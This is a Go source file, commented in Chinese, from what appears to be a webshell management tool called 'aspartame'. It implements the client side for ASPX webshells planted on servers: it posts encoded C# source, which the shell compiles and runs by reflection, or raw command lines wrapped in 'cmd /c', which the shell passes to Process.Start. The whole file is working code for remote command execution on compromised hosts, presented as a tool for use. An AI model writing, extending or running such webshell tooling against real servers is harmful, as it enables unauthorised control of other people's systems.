// Package aspx 是 ASPX（编译执行型）shell 的传输封装，对等 Java service/protocol/AspxShellProtocol.java。
//
// 服务端有两种 ASPX 形态（Java 遗留，两条都保留支持）：
//  1. 编译执行型 a.aspx（推荐，本工具生成的那种）：body 是（按 encryptor 编码的）C# 源码，
//     服务端 decodeBodyFragment → CSharpCodeProvider 编译 → 反射调 R.run/Run；
//  2. 命令行型 a.aspx（老模板）：body 整体是命令行，服务端 Process.Start 执行。
//
// 当前实现：编译执行型（SendCode）；命令行型保留 SendRawCommand 供老目标使用。
package aspx

import (
	"context"
	"strings"

	"aspartame/internal/engine/csgen"
	"aspartame/internal/engine/encryptor"
	"aspartame/internal/engine/proto"
	"aspartame/internal/httpx"
)

// Type 是卡片类型常量。
const Type = "ASPX"

// WrapCommand 把任意命令包成 cmd.exe 可执行的形式（对等 Java AspxShellProtocol.wrapCommand）：
//   - 去掉 CR/LF（会破坏命令行解析）；
//   - 已经是 cmd /c 开头的不重复包裹（防递归）。
func WrapCommand(command string) string {
	s := strings.ReplaceAll(command, "\r", "")
	s = strings.ReplaceAll(s, "\n", "")
	trimmed := strings.ToLower(strings.TrimSpace(s))
	if strings.HasPrefix(trimmed, "cmd /c ") || strings.HasPrefix(trimmed, "cmd.exe /c ") {
		return s
	}
	return "cmd /c " + s
}

// SendCode 发送（已编码的）C# 源码给编译执行型 a.aspx。
func SendCode(ctx context.Context, t *proto.Target, encodedCsSource string) *httpx.Response {
	return t.PostRaw(ctx, encodedCsSource)
}

// SendRawCode 发送原始 C# 源码（None 编码）。
func SendRawCode(ctx context.Context, t *proto.Target, csSource string) *httpx.Response {
	return SendCode(ctx, t, encryptor.EncodeCSSource(csSource, "none"))
}

// SendRawCommand 发送命令行给命令行型 a.aspx（老模板；自动补 cmd /c 前缀）。
func SendRawCommand(ctx context.Context, t *proto.Target, payload string) *httpx.Response {
	return t.PostRaw(ctx, WrapCommand(payload))
}

// Dialect 返回该目标该用哪种 C# 方言。
//
// 默认 DialectContext（`Run(HttpContext)`）—— 与 Java 的 a.aspx/a.ashx/a.asmx 生成模板一致；
// 如果目标上跑的是 ECDH/MAGIC 隧道模板（它们会把 `run(HttpResponse)` 改写成 `run()`），
// 由隧道驱动自己走 DialectResponse 路径（Stage 2B）。
func Dialect() csgen.Dialect { return csgen.DialectContext }
